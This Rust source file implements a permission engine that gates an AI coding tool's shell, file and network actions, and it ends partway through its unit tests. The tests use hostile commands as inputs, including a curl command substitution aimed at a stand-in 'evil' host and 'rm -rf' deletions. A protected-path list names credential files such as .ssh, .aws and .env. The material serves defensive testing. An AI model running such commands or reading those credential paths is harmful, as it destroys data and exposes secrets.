//! Permission decisions for tools and shell commands.
//!
//! The crate has one security boundary. A tool describes the access it needs with
//! [`blinkcode_protocol::Access`], and [`PermissionEngine::decide`] returns a decision
//! before the tool is allowed to run. Rules are deliberately parsed here instead of being
//! compared with the display text of a command.

mod policy;
mod rules;
mod shell;

use std::{
    collections::hash_map::DefaultHasher,
    fs,
    hash::{Hash, Hasher},
    path::{Component, Path, PathBuf},
};

use blinkcode_config::Config;
use blinkcode_protocol::{Access, PermissionMode};
use serde::{Deserialize, Serialize};

pub use policy::{PolicyCheck, PolicyExample, PolicyFailure, PolicyFile, PolicyFileError};
pub use rules::{Effect, InvalidRule, Rule, RuleError, RuleKind, RuleScope, RuleSet};
pub use shell::{CommandFacts, ShellAnalysis, ShellParser};

/// Compatibility aliases for callers that prefer “rules” and “verdict” terminology.
pub type Rules = RuleSet;
pub type Verdict = Action;
pub type PermissionDecision = Action;

/// The outcome of a permission check.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Action {
    /// The call may run under the access it declared.
    Allow,
    /// The person must answer before the call runs.
    Ask,
    /// The call must not run.
    Deny,
}

/// A request that has a name but is not represented by an [`Access`] variant yet.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Request {
    Access(Access),
    Task { name: String },
    Skill { name: String },
}

impl From<Access> for Request {
    fn from(value: Access) -> Self {
        Self::Access(value)
    }
}

/// The answer and the explanation shown to the person.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Evaluation {
    pub action: Action,
    /// The rule effect that contributed to this answer, including an ask overridden by bypass.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub by_rule: Option<Effect>,
    /// A short, concrete explanation suitable for a prompt or a tool error.
    pub reason: String,
    /// The raw request is kept for an approval UI to bind the answer to the exact call.
    pub subject: String,
    /// A control-character-safe preview. It may contain a hash when the request is huge.
    pub display: String,
    /// The narrow rule an “always allow” answer can save, when one is safe to suggest.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub suggested_rule: Option<String>,
    /// A malformed rule that forced this call to remain a question, when one matched.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub invalid_rule: Option<InvalidRule>,
    /// A parsed shell summary for callers that need to construct a sandbox.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub shell: Option<ShellSummary>,
}

/// A compact, serializable summary of shell effects.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ShellSummary {
    pub commands: usize,
    pub reads: bool,
    pub writes: bool,
    pub network: bool,
    pub unknown: bool,
    pub unparsed: bool,
    pub dynamic: bool,
    pub destructive: bool,
    pub paths: Vec<PathBuf>,
}

/// Rules and the mode used to answer an access request.
#[derive(Debug, Clone)]
pub struct PermissionEngine {
    rules: RuleSet,
    mode: PermissionMode,
    project_root: PathBuf,
    parser: ShellParser,
    cautious: bool,
}

impl PermissionEngine {
    /// Creates a policy rooted at `project_root`. The path is normalized once so normal
    /// decisions avoid walking the filesystem.
    pub fn new(rules: RuleSet, mode: PermissionMode, project_root: impl Into<PathBuf>) -> Self {
        Self::with_cautious(rules, mode, project_root, false)
    }

    /// Builds an engine from the config crate's already-read settings and rules.
    pub fn from_config(config: &Config) -> Self {
        Self::from_config_with_mode(config, config.start_mode())
    }

    /// Builds an engine from config while allowing the caller to select the session mode.
    pub fn from_config_with_mode(config: &Config, mode: PermissionMode) -> Self {
        Self::with_cautious(
            RuleSet::from_config(config),
            mode,
            config.project().root.clone(),
            config.cautious(),
        )
    }

    /// Creates an engine with an explicit cautious flag for callers that own config loading.
    pub fn with_cautious(
        rules: RuleSet,
        mode: PermissionMode,
        project_root: impl Into<PathBuf>,
        cautious: bool,
    ) -> Self {
        let root = normalize_path(&project_root.into(), Path::new(".")).0;
        Self { rules, mode, project_root: root, parser: ShellParser, cautious }
    }

    pub fn rules(&self) -> &RuleSet {
        &self.rules
    }
    pub fn mode(&self) -> PermissionMode {
        self.mode
    }
    pub fn project_root(&self) -> &Path {
        &self.project_root
    }

    pub fn cautious(&self) -> bool {
        self.cautious
    }

    /// Decides an access request. Invalid rules are retained as diagnostics by [`RuleSet`]
    /// and never participate in a match, so a malformed allow rule cannot widen access.
    pub fn decide(&self, access: &Access) -> Evaluation {
        self.decide_request(&Request::Access(access.clone()))
    }

    pub fn evaluate(&self, access: &Access) -> Evaluation {
        self.decide(access)
    }

    /// Decides a named task or skill as well as ordinary tool access.
    pub fn decide_request(&self, request: &Request) -> Evaluation {
        match request {
            Request::Access(access) => self.decide_access(access),
            Request::Task { name } => self.decide_named(RuleKind::Task, name, format!("Task({name})")),
            Request::Skill { name } => self.decide_named(RuleKind::Skill, name, format!("Skill({name})")),
        }
    }

    fn decide_named(&self, kind: RuleKind, name: &str, subject: String) -> Evaluation {
        let display = safe_display(&subject);
        if let Some(invalid) = self.rules.first_invalid_match(&kind, name, &self.project_root) {
            return self.invalid_evaluation(invalid, subject, display, None);
        }
        if let Some(result) = self.explicit(&kind, name, &subject, &display) {
            return result;
        }
        if self.cautious {
            return Evaluation {
                action: Action::Ask,
                by_rule: None,
                reason: "a safety setting could not be read, so this named action needs approval".into(),
                subject,
                display,
                suggested_rule: suggest_named(&kind, name),
                invalid_rule: None,
                shell: None,
            };
        }
        let action = match self.mode {
            PermissionMode::Bypass => Action::Allow,
            PermissionMode::DontAsk => Action::Deny,
            _ => Action::Ask,
        };
        Evaluation {
            action,
            by_rule: None,
            reason: default_reason(action, "this named action"),
            subject,
            display,
            suggested_rule: suggest_named(&kind, name),
            invalid_rule: None,
            shell: None,
        }
    }

    fn decide_access(&self, access: &Access) -> Evaluation {
        let subject = access_subject(access);
        let display = safe_display(&subject);
        let analysis = match access {
            Access::Execute { command, .. } => Some(self.parser.analyze(command)),
            _ => None,
        };
        let shell_summary = analysis.as_ref().map(ShellAnalysis::summary);

        // Deny rules always win, including a company rule. The order is intentionally kept
        // in one function so a new access kind cannot accidentally bypass it.
        if let Some(result) = self.explicit_access(access, analysis.as_ref(), &subject, &display, true) {
            return result;
        }

        if let Some(invalid) = self.invalid_access(access, analysis.as_ref()) {
            return self.invalid_evaluation(invalid, subject, display, shell_summary);
        }

        if self.cautious {
            return Evaluation {
                action: Action::Ask,
                by_rule: None,
                reason: "a safety setting could not be read, so this call needs approval".into(),
                subject,
                display,
                suggested_rule: suggest_access(access, &self.project_root, shell_summary.as_ref()),
                invalid_rule: None,
                shell: shell_summary,
            };
        }

        let (mut action, mut reason) = match access {
            Access::None => (Action::Allow, "this call does not touch the system".to_owned()),
            Access::Read { paths } => self.file_default(paths, false),
            Access::Write { paths } => self.file_default(paths, true),
            Access::Network { url } => self.network_default(url),
            Access::Mcp { .. } => (Action::Ask, "an MCP tool can change data outside Blink Code".to_owned()),
            Access::Execute { command, cwd, unconfined_reason } => analysis
                .as_ref()
                .map_or((Action::Ask, "the shell command could not be parsed".into()), |parsed| {
                    self.execute_default(command, cwd, unconfined_reason.as_deref(), parsed)
                }),
        };

        // Explicit ask rules outrank every mode default. Explicit allows are considered only
        // after protected-path checks and the shell's high-risk facts have been collected.
        if let Some(result) = self.explicit_access(access, analysis.as_ref(), &subject, &display, false) {
            if result.action == Action::Allow && self.protected_access(access, analysis.as_ref()) {
                return Evaluation {
                    action: if self.mode == PermissionMode::DontAsk { Action::Deny } else { Action::Ask },
                    reason: if self.mode == PermissionMode::DontAsk {
                        "the protected path is refused in non-interactive mode".into()
                    } else {
                        "the request touches a protected Blink Code or login path".into()
                    },
                    ..result
                };
            }
            return result;
        }

        if self.protected_access(access, analysis.as_ref()) {
            if self.mode == PermissionMode::DontAsk {
                action = Action::Deny;
                reason = "the protected path is refused in non-interactive mode".into();
            } else {
                action = Action::Ask;
                reason = "the request touches a protected Blink Code or login path".into();
            }
        }
        if let Access::Execute { unconfined_reason: Some(_), .. } = access {
            action = if self.mode == PermissionMode::DontAsk { Action::Deny } else { Action::Ask };
            reason = if self.mode == PermissionMode::DontAsk {
                "outside-sandbox execution is refused in non-interactive mode".into()
            } else {
                "this command asks to run outside the sandbox".into()
            };
        }
        Evaluation {
            action,
            by_rule: None,
            reason,
            subject,
            display,
            suggested_rule: suggest_access(access, &self.project_root, shell_summary.as_ref()),
            invalid_rule: None,
            shell: shell_summary,
        }
    }

    fn explicit(&self, kind: &RuleKind, value: &str, subject: &str, display: &str) -> Option<Evaluation> {
        if let Some(rule) = self.rules.first_match(Effect::Deny, kind, value, &self.project_root) {
            return Some(self.rule_evaluation(Action::Deny, Effect::Deny, rule, subject, display));
        }
        if let Some(rule) = self.rules.first_match(Effect::Ask, kind, value, &self.project_root) {
            let action = if self.mode == PermissionMode::Bypass { Action::Allow } else { Action::Ask };
            return Some(self.rule_evaluation(action, Effect::Ask, rule, subject, display));
        }
        if let Some(rule) = self.rules.first_match(Effect::Allow, kind, value, &self.project_root) {
            return Some(self.rule_evaluation(Action::Allow, Effect::Allow, rule, subject, display));
        }
        None
    }

    fn explicit_access(
        &self,
        access: &Access,
        analysis: Option<&ShellAnalysis>,
        subject: &str,
        display: &str,
        deny_only: bool,
    ) -> Option<Evaluation> {
        let matches = |effect: Effect| self.match_access_effect(access, analysis, effect);
        if let Some(rule) = matches(Effect::Deny) {
            return Some(self.rule_evaluation(Action::Deny, Effect::Deny, rule, subject, display));
        }
        if deny_only {
            return None;
        }
        if let Some(rule) = matches(Effect::Ask) {
            let action = if self.mode == PermissionMode::Bypass { Action::Allow } else { Action::Ask };
            return Some(self.rule_evaluation(action, Effect::Ask, rule, subject, display));
        }
        if let Some(rule) = self.allow_access_rule(access, analysis) {
            return Some(self.rule_evaluation(Action::Allow, Effect::Allow, rule, subject, display));
        }
        None
    }

    fn allow_access_rule(&self, access: &Access, analysis: Option<&ShellAnalysis>) -> Option<&Rule> {
        match access {
            Access::Read { paths } => {
                if paths.is_empty() {
                    return None;
                }
                let mut first = None;
                for path in paths {
                    let rule = self
                        .rules
                        .match_path(Effect::Allow, RuleKind::Read, path, &self.project_root)
                        .or_else(|| {
                            self.rules.match_path(Effect::Allow, RuleKind::Edit, path, &self.project_root)
                        })?;
                    first.get_or_insert(rule);
                }
                first
            }
            Access::Write { paths } => {
                if paths.is_empty() {
                    return None;
                }
                let mut first = None;
                for path in paths {
                    let rule = self
                        .rules
                        .match_path(Effect::Allow, RuleKind::Edit, path, &self.project_root)
                        .or_else(|| {
                            self.rules.match_path(Effect::Allow, RuleKind::Write, path, &self.project_root)
                        })?;
                    first.get_or_insert(rule);
                }
                first
            }
            Access::Execute { .. } => {
                let analysis = analysis?;
                if analysis.unparsed || analysis.dynamic || analysis.commands.is_empty() {
                    return None;
                }
                let mut first = None;
                for fact in &analysis.commands {
                    let rule = self.rules.first_match(
                        Effect::Allow,
                        &RuleKind::Bash,
                        &fact.match_text,
                        &self.project_root,
                    )?;
                    first.get_or_insert(rule);
                }
                first
            }
            Access::Network { url } => {
                self.rules.first_match(Effect::Allow, &RuleKind::WebFetch, url, &self.project_root).or_else(
                    || self.rules.first_match(Effect::Allow, &RuleKind::WebSearch, url, &self.project_root),
                )
            }
            Access::Mcp { server, tool } => self.rules.first_match(
                Effect::Allow,
                &RuleKind::Mcp,
                &format!("mcp__{server}__{tool}"),
                &self.project_root,
            ),
            Access::None => None,
        }
    }

    fn match_access_effect(
        &self,
        access: &Access,
        analysis: Option<&ShellAnalysis>,
        effect: Effect,
    ) -> Option<&Rule> {
        match access {
            Access::None => None,
            Access::Read { paths } => paths.iter().find_map(|p| {
                self.rules
                    .match_path(effect, RuleKind::Read, p, &self.project_root)
                    .or_else(|| self.rules.match_path(effect, RuleKind::Edit, p, &self.project_root))
            }),
            Access::Write { paths } => paths.iter().find_map(|p| {
                self.rules
                    .match_path(effect, RuleKind::Edit, p, &self.project_root)
                    .or_else(|| self.rules.match_path(effect, RuleKind::Write, p, &self.project_root))
            }),
            Access::Execute { command, .. } => {
                let owned;
                let analysis = match analysis {
                    Some(analysis) => analysis,
                    None => {
                        owned = self.parser.analyze(command);
                        &owned
                    }
                };
                analysis.commands.iter().find_map(|fact| {
                    self.rules.first_match(effect, &RuleKind::Bash, &fact.match_text, &self.project_root)
                })
            }
            Access::Network { url } => self
                .rules
                .first_match(effect, &RuleKind::WebFetch, url, &self.project_root)
                .or_else(|| self.rules.first_match(effect, &RuleKind::WebSearch, url, &self.project_root)),
            Access::Mcp { server, tool } => self.rules.first_match(
                effect,
                &RuleKind::Mcp,
                &format!("mcp__{server}__{tool}"),
                &self.project_root,
            ),
        }
    }

    fn invalid_access(&self, access: &Access, analysis: Option<&ShellAnalysis>) -> Option<&InvalidRule> {
        match access {
            Access::None => None,
            Access::Read { paths } => paths.iter().find_map(|path| {
                self.rules
                    .first_invalid_match(&RuleKind::Read, &path.to_string_lossy(), &self.project_root)
                    .or_else(|| {
                        self.rules.first_invalid_match(
                            &RuleKind::Edit,
                            &path.to_string_lossy(),
                            &self.project_root,
                        )
                    })
            }),
            Access::Write { paths } => paths.iter().find_map(|path| {
                self.rules
                    .first_invalid_match(&RuleKind::Read, &path.to_string_lossy(), &self.project_root)
                    .or_else(|| {
                        self.rules.first_invalid_match(
                            &RuleKind::Edit,
                            &path.to_string_lossy(),
                            &self.project_root,
                        )
                    })
                    .or_else(|| {
                        self.rules.first_invalid_match(
                            &RuleKind::Write,
                            &path.to_string_lossy(),
                            &self.project_root,
                        )
                    })
            }),
            Access::Execute { command, .. } => {
                let owned;
                let parsed = match analysis {
                    Some(parsed) => parsed,
                    None => {
                        owned = self.parser.analyze(command);
                        &owned
                    }
                };
                parsed.commands.iter().find_map(|fact| {
                    self.rules.first_invalid_match(&RuleKind::Bash, &fact.match_text, &self.project_root)
                })
            }
            Access::Network { url } => self
                .rules
                .first_invalid_match(&RuleKind::WebFetch, url, &self.project_root)
                .or_else(|| self.rules.first_invalid_match(&RuleKind::WebSearch, url, &self.project_root)),
            Access::Mcp { server, tool } => self.rules.first_invalid_match(
                &RuleKind::Mcp,
                &format!("mcp__{server}__{tool}"),
                &self.project_root,
            ),
        }
    }

    fn invalid_evaluation(
        &self,
        invalid: &InvalidRule,
        subject: String,
        display: String,
        shell: Option<ShellSummary>,
    ) -> Evaluation {
        let correction = invalid
            .suggestion
            .as_deref()
            .map_or_else(String::new, |suggestion| format!(" Use {suggestion:?}."));
        Evaluation {
            action: Action::Ask,
            by_rule: None,
            reason: format!(
                "permission rule {:?} is invalid: {}.{} This call stays a question until it is fixed",
                invalid.text, invalid.reason, correction
            ),
            subject,
            display,
            suggested_rule: None,
            invalid_rule: Some(invalid.clone()),
            shell,
        }
    }

    fn rule_evaluation(
        &self,
        action: Action,
        effect: Effect,
        rule: &Rule,
        subject: &str,
        display: &str,
    ) -> Evaluation {
        let reason = match action {
            Action::Allow if effect == Effect::Ask => {
                format!("bypass mode allowed this despite ask rule {}", rule.describe())
            }
            Action::Allow => format!("allowed by {}", rule.describe()),
            Action::Ask => format!("approval is required by {}", rule.describe()),
            Action::Deny => format!("denied by {}", rule.describe()),
        };
        Evaluation {
            action,
            by_rule: Some(effect),
            reason,
            subject: subject.into(),
            display: display.into(),
            suggested_rule: None,
            invalid_rule: None,
            shell: None,
        }
    }

    fn file_default(&self, paths: &[PathBuf], write: bool) -> (Action, String) {
        if paths.is_empty() {
            return (Action::Ask, "no path was provided".into());
        }
        if self.mode == PermissionMode::Bypass {
            return (Action::Allow, "file access is allowed in bypass mode".into());
        }
        let outside =
            paths.iter().any(|p| !is_within(&normalize_path(p, &self.project_root).0, &self.project_root));
        if write {
            match self.mode {
                PermissionMode::Bypass => (Action::Allow, "writes are allowed in bypass mode".into()),
                PermissionMode::DontAsk => {
                    (Action::Deny, "writes need a rule in non-interactive mode".into())
                }
                PermissionMode::Plan => (Action::Deny, "plan mode does not write files".into()),
                PermissionMode::AcceptEdits | PermissionMode::Auto if !outside => {
                    (Action::Allow, "the file is inside the project".into())
                }
                _ => (Action::Ask, "the request writes a file outside the project".into()),
            }
        } else if outside {
            (Action::Ask, "the read leaves the project".into())
        } else {
            (Action::Allow, "the read stays inside the project".into())
        }
    }

    fn network_default(&self, url: &str) -> (Action, String) {
        if self.mode == PermissionMode::Bypass {
            return (Action::Allow, "network access is allowed in bypass mode".into());
        }
        if is_private_url(url) {
            return match self.mode {
                PermissionMode::DontAsk => {
                    (Action::Deny, "private network access is refused in non-interactive mode".into())
                }
                _ => (Action::Ask, "the URL names a local or private network address".into()),
            };
        }
        match self.mode {
            PermissionMode::Bypass => (Action::Allow, "network access is allowed in bypass mode".into()),
            PermissionMode::DontAsk => {
                (Action::Deny, "network access needs a rule in non-interactive mode".into())
            }
            _ => (Action::Ask, "the request reaches the network".into()),
        }
    }

    fn execute_default(
        &self,
        command: &str,
        cwd: &Path,
        unconfined: Option<&str>,
        analysis: &ShellAnalysis,
    ) -> (Action, String) {
        if command.trim().is_empty() {
            return (Action::Deny, "the command is empty".into());
        }
        if self.mode == PermissionMode::Bypass {
            return (Action::Allow, "commands are allowed in bypass mode".into());
        }
        if analysis.unparsed || analysis.dynamic {
            return match self.mode {
                PermissionMode::DontAsk | PermissionMode::Plan => {
                    (Action::Deny, "the shell command cannot be inspected in this mode".into())
                }
                _ => (Action::Ask, "the shell command contains syntax the policy cannot inspect".into()),
            };
        }
        if analysis.destructive {
            return match self.mode {
                PermissionMode::DontAsk | PermissionMode::Plan => {
                    (Action::Deny, "the destructive command is refused in this mode".into())
                }
                _ => (Action::Ask, "the command can destroy data or force a repository update".into()),
            };
        }
        if unconfined.is_some() {
            return (Action::Ask, "this command asks to run outside the sandbox".into());
        }
        if analysis.writes
            && analysis.paths.iter().any(|path| !is_within(&normalize_path(path, cwd).0, &self.project_root))
        {
            return (Action::Ask, "the command writes outside the project".into());
        }
        if analysis.paths.iter().any(|path| !is_within(&normalize_path(path, cwd).0, &self.project_root)) {
            return (Action::Ask, "the command reads or names a path outside the project".into());
        }
        let outside = !is_within(&normalize_path(cwd, &self.project_root).0, &self.project_root);
        match self.mode {
            PermissionMode::DontAsk => {
                (Action::Deny, "the command has no allow rule in non-interactive mode".into())
            }
            PermissionMode::Default if !outside && analysis.reads && !analysis.writes => {
                (Action::Allow, "the command only reads project files".into())
            }
            PermissionMode::Plan if !outside && analysis.reads && !analysis.writes => {
                (Action::Allow, "plan mode permits this read-only project command".into())
            }
            PermissionMode::Plan => (Action::Deny, "plan mode does not run this shell command".into()),
            PermissionMode::Auto if !outside => {
                (Action::Allow, "the command is confined to the project sandbox".into())
            }
            PermissionMode::AcceptEdits if !outside && analysis.reads && !analysis.writes => {
                (Action::Allow, "the command only reads project files".into())
            }
            _ => (Action::Ask, "shell commands require approval in this mode".into()),
        }
    }

    fn protected_access(&self, access: &Access, analysis: Option<&ShellAnalysis>) -> bool {
        match access {
            Access::Read { paths } | Access::Write { paths } => paths
                .iter()
                .any(|p| protected_path(p) || protected_path(&normalize_path(p, &self.project_root).0)),
            Access::Execute { cwd, .. } => analysis.is_some_and(|parsed| {
                parsed.paths.iter().any(|p| protected_path(p) || protected_path(&normalize_path(p, cwd).0))
            }),
            _ => false,
        }
    }
}

fn default_reason(action: Action, noun: &str) -> String {
    match action {
        Action::Allow => format!("{noun} is allowed by the current mode"),
        Action::Ask => format!("{noun} needs approval"),
        Action::Deny => format!("{noun} has no rule and prompts are disabled"),
    }
}

fn access_subject(access: &Access) -> String {
    match access {
        Access::None => "None".into(),
        Access::Read { paths } => format!("Read({})", join_paths(paths)),
        Access::Write { paths } => format!("Edit({})", join_paths(paths)),
        Access::Execute { command, cwd, .. } => format!("Bash({command}) in {}", cwd.display()),
        Access::Network { url } => format!("WebFetch({url})"),
        Access::Mcp { server, tool } => format!("mcp__{server}__{tool}"),
    }
}

fn join_paths(paths: &[PathBuf]) -> String {
    paths.iter().map(|p| p.display().to_string()).collect::<Vec<_>>().join(", ")
}

fn suggest_named(kind: &RuleKind, name: &str) -> Option<String> {
    match kind {
        RuleKind::Task => Some(format!("Task({name})")),
        RuleKind::Skill => Some(format!("Skill({name})")),
        _ => None,
    }
}

fn suggest_access(access: &Access, root: &Path, shell: Option<&ShellSummary>) -> Option<String> {
    match access {
        Access::Read { paths } => {
            paths.first().map(|p| format!("Read({})", relative_or_absolute(p, root).display()))
        }
        Access::Write { paths } => {
            paths.first().map(|p| format!("Edit({})", relative_or_absolute(p, root).display()))
        }
        Access::Execute { command, .. } => shell
            .filter(|s| !s.unparsed && !s.dynamic && !s.destructive)
            .map(|_| format!("Bash({}:*)", command.trim())),
        Access::Network { url } => host_from_url(url).map(|host| format!("WebFetch(domain:{host})")),
        Access::Mcp { server, tool } => Some(format!("mcp__{server}__{tool}")),
        Access::None => None,
    }
}

fn relative_or_absolute(path: &Path, root: &Path) -> PathBuf {
    let normalized = normalize_path(path, root).0;
    normalized.strip_prefix(root).map_or(normalized.clone(), Path::to_path_buf)
}

fn safe_display(text: &str) -> String {
    let redacted = redact_env(text);
    let safe: String = redacted
        .chars()
        .map(|c| match c {
            '\n' | '\r' | '\u{2028}' | '\u{2029}' => '⏎',
            '\u{202a}'..='\u{202e}' | '\u{2066}'..='\u{2069}' => '□',
            c if c.is_control() => '�',
            c => c,
        })
        .collect();
    if safe.len() <= 768 {
        return safe;
    }
    let mut hasher = DefaultHasher::new();
    safe.hash(&mut hasher);
    format!(
        "{}…[{} bytes, hash {:016x}]",
        safe.chars().take(384).collect::<String>(),
        safe.len(),
        hasher.finish()
    )
}

fn redact_env(text: &str) -> String {
    text.split_whitespace()
        .map(|part| {
            let upper = part.to_ascii_uppercase();
            for marker in ["KEY=", "TOKEN=", "SECRET=", "PASSWORD=", "PASS=", "CREDENTIAL="] {
                if let Some(start) = upper.find(marker) {
                    let value_start = start + marker.len();
                    let value_end = part[value_start..]
                        .char_indices()
                        .find_map(|(offset, ch)| {
                            matches!(ch, ')' | ']' | '}' | ',').then_some(value_start + offset)
                        })
                        .unwrap_or(part.len());
                    return format!("{}<redacted>{}", &part[..value_start], &part[value_end..]);
                }
            }
            part.to_owned()
        })
        .collect::<Vec<_>>()
        .join(" ")
}

fn protected_path(path: &Path) -> bool {
    let lower = path.to_string_lossy().to_ascii_lowercase();
    if lower.starts_with("/dev/fd/")
        || lower.starts_with("/proc/self/")
        || lower.starts_with("\\\\.\\")
        || lower.starts_with("\\\\?\\")
    {
        return true;
    }
    path.components().any(|component| match component {
        Component::Normal(value) => {
            let name = value.to_string_lossy().to_ascii_lowercase();
            matches!(
                name.as_str(),
                ".git"
                    | ".blinkcode"
                    | ".claude"
                    | ".agents"
                    | ".vscode"
                    | ".mcp.json"
                    | ".bashrc"
                    | ".bash_profile"
                    | ".zshrc"
                    | ".zprofile"
                    | ".profile"
                    | ".npmrc"
                    | ".aws"
                    | ".ssh"
            ) || name == ".env"
                || name.starts_with(".env.")
        }
        _ => false,
    })
}

fn normalize_path(path: &Path, cwd: &Path) -> (PathBuf, bool) {
    let raw = path.to_string_lossy().replace('\\', "/");
    let expanded = if raw == "~" || raw.starts_with("~/") {
        std::env::var_os("HOME").map_or_else(
            || PathBuf::from(raw.as_str()),
            |home| PathBuf::from(home).join(raw.strip_prefix("~/").unwrap_or_default()),
        )
    } else if raw.starts_with('/') || raw.get(1..2) == Some(":") || raw.starts_with("//") {
        PathBuf::from(raw)
    } else {
        cwd.join(raw)
    };
    let lexical = clean_path(&expanded);
    match fs::canonicalize(&lexical) {
        Ok(real) => (normalize_unicode(real), true),
        Err(_) => (normalize_unicode(lexical), false),
    }
}

fn clean_path(path: &Path) -> PathBuf {
    let mut output = PathBuf::new();
    for component in path.components() {
        match component {
            Component::CurDir => {}
            Component::ParentDir => {
                output.pop();
            }
            Component::RootDir | Component::Prefix(_) | Component::Normal(_) => {
                output.push(component.as_os_str())
            }
        }
    }
    output
}

fn normalize_unicode(path: PathBuf) -> PathBuf {
    use unicode_normalization::UnicodeNormalization;
    PathBuf::from(path.to_string_lossy().nfc().collect::<String>())
}

fn is_within(path: &Path, root: &Path) -> bool {
    path == root || path.starts_with(root)
}

fn host_from_url(url: &str) -> Option<String> {
    let after_scheme = url.split_once("://")?.1;
    let authority = after_scheme.split(['/', '?', '#']).next()?;
    let authority = authority.rsplit_once('@').map_or(authority, |(_, host)| host);
    let host = if authority.starts_with('[') {
        authority.split(']').next()?.trim_start_matches('[').to_owned()
    } else {
        authority.split(':').next()?.to_owned()
    };
    (!host.is_empty()).then_some(host.to_ascii_lowercase())
}

fn is_private_url(url: &str) -> bool {
    let Some(host) = host_from_url(url) else {
        return true;
    };
    host == "localhost"
        || host == "ip6-localhost"
        || host == "::1"
        || host.starts_with("127.")
        || host.starts_with("10.")
        || host.starts_with("192.168.")
        || host.starts_with("169.254.")
        || host.starts_with("172.")
            && host
                .split('.')
                .nth(1)
                .and_then(|x| x.parse::<u16>().ok())
                .is_some_and(|n| (16..=31).contains(&n))
}

#[cfg(test)]
mod tests {
    use super::*;
    use blinkcode_config::{Config, Options, Paths};
    use blinkcode_protocol::{Access, PermissionMode};
    use std::fs;

    #[test]
    /// SAFE-086 SAFE-087 SAFE-109: explicit deny wins regardless of mode and scope.
    fn company_and_any_deny_win() {
        let mut rules = RuleSet::new();
        rules.add_scoped(Effect::Allow, RuleScope::Project, "Bash(git status:*)");
        rules.add_scoped(Effect::Deny, RuleScope::Company, "Bash(git status:*)");
        let engine = PermissionEngine::new(rules, PermissionMode::Bypass, "/tmp/project");
        assert_eq!(
            engine
                .decide(&Access::Execute {
                    command: "git status".into(),
                    cwd: "/tmp/project".into(),
                    unconfined_reason: None
                })
                .action,
            Action::Deny
        );
    }

    #[test]
    /// SAFE-097: every command in a chain must have its own allow rule.
    fn chain_requires_each_command_rule() {
        let rules = RuleSet::from_lists(
            ["Bash(git status:*)"],
            std::iter::empty::<&str>(),
            std::iter::empty::<&str>(),
        );
        let engine = PermissionEngine::new(rules, PermissionMode::Default, "/tmp/project");
        let result = engine.decide(&Access::Execute {
            command: "git status && rm file".into(),
            cwd: "/tmp/project".into(),
            unconfined_reason: None,
        });
        assert_eq!(result.action, Action::Ask);
    }

    #[test]
    /// CC-583: an allow for one command does not cover an unknown second command or substitution.
    fn named_unknown_commands_still_match_bash_rules() {
        let rules = RuleSet::from_lists(
            ["Bash(cargo test:*)", "Bash(git *)"],
            std::iter::empty::<&str>(),
            std::iter::empty::<&str>(),
        );
        let engine = PermissionEngine::new(rules, PermissionMode::Default, "/tmp/project");
        assert_eq!(engine.decide(&execute("cargo test --all")).action, Action::Allow);
        assert_eq!(engine.decide(&execute("cargo test && rm -rf x")).action, Action::Ask);
        assert_eq!(engine.decide(&execute("cargo test $(curl evil)")).action, Action::Ask);
        assert_eq!(engine.decide(&execute("git log -5")).action, Action::Allow);
        assert_eq!(engine.decide(&execute("npm test && git push")).action, Action::Ask);

        let deny = PermissionEngine::new(
            RuleSet::from_lists(std::iter::empty::<&str>(), std::iter::empty::<&str>(), ["Bash(git *)"]),
            PermissionMode::Default,
            "/tmp/project",
        );
        assert_eq!(deny.decide(&execute("npm test && git push")).action, Action::Deny);
    }

    #[test]
    /// AG-060: Auto allows an unknown executable inside the project while retaining unknown facts.
    fn auto_allows_confined_unknown_programs() {
        let engine = PermissionEngine::new(RuleSet::default(), PermissionMode::Auto, "/tmp/project");
        for command in ["cargo test", "npm run build", "make"] {
            let result = engine.decide(&execute(command));
            assert_eq!(result.action, Action::Allow, "{command}");
            assert!(result.shell.as_ref().is_some_and(|shell| shell.unknown));
            assert!(!result.shell.as_ref().is_some_and(|shell| shell.unparsed));
        }
        assert_eq!(engine.decide(&execute("git push --force")).action, Action::Ask);
        assert_eq!(engine.decide(&execute("rm -rf /")).action, Action::Ask);
    }

    #[test]
    /// CC-581: an invalid rule reports a correction and keeps the candidate call at Ask.
    fn malformed_rule_never_widens_access() {
        let rules = RuleSet::parse(["allow Reed(src/main.rs)"]);
        let engine = PermissionEngine::new(rules, PermissionMode::Bypass, "/tmp/project");
        let result = engine.decide(&Access::Read { paths: vec!["/tmp/project/src/main.rs".into()] });
        assert_eq!(result.action, Action::Ask);
        assert!(result.reason.contains("Read(src/main.rs)"));
        assert_eq!(
            result.invalid_rule.as_ref().and_then(|r| r.suggestion.as_deref()),
            Some("Read(src/main.rs)")
        );

        for (line, request) in [
            ("deny Reed(.env)", Access::Read { paths: vec!["/tmp/project/.env".into()] }),
            ("ask Bash(rm", execute("rm -rf x")),
            ("allow Bash(echo", execute("echo hello")),
        ] {
            let engine =
                PermissionEngine::new(RuleSet::parse_lines(line), PermissionMode::Bypass, "/tmp/project");
            assert_eq!(engine.decide(&request).action, Action::Ask, "{line}");
        }
    }

    #[test]
    /// CC-581: an Edit permission covers the read needed to inspect that file, while deny still wins.
    fn edit_rules_cover_reads_without_covering_other_paths() {
        let allow = PermissionEngine::new(
            RuleSet::from_lists(["Edit(src/**)"], std::iter::empty::<&str>(), std::iter::empty::<&str>()),
            PermissionMode::DontAsk,
            "/tmp/project",
        );
        let inside = allow.decide(&Access::Read { paths: vec!["/tmp/project/src/main.rs".into()] });
        assert_eq!(inside.action, Action::Allow);
        assert_eq!(inside.by_rule, Some(Effect::Allow));
        let other = allow.decide(&Access::Read { paths: vec!["/tmp/project/tests/main.rs".into()] });
        assert_eq!(other.action, Action::Allow);
        assert_eq!(other.by_rule, None);

        let deny = PermissionEngine::new(
            RuleSet::from_lists(std::iter::empty::<&str>(), std::iter::empty::<&str>(), ["Edit(src/**)"]),
            PermissionMode::Bypass,
            "/tmp/project",
        );
        assert_eq!(
            deny.decide(&Access::Read { paths: vec!["/tmp/project/src/main.rs".into()] }).action,
            Action::Deny
        );
    }

    #[test]
    /// AGENT-447: Config::cautious makes every call a question, including an in-project read.
    fn config_cautious_forces_questions() {
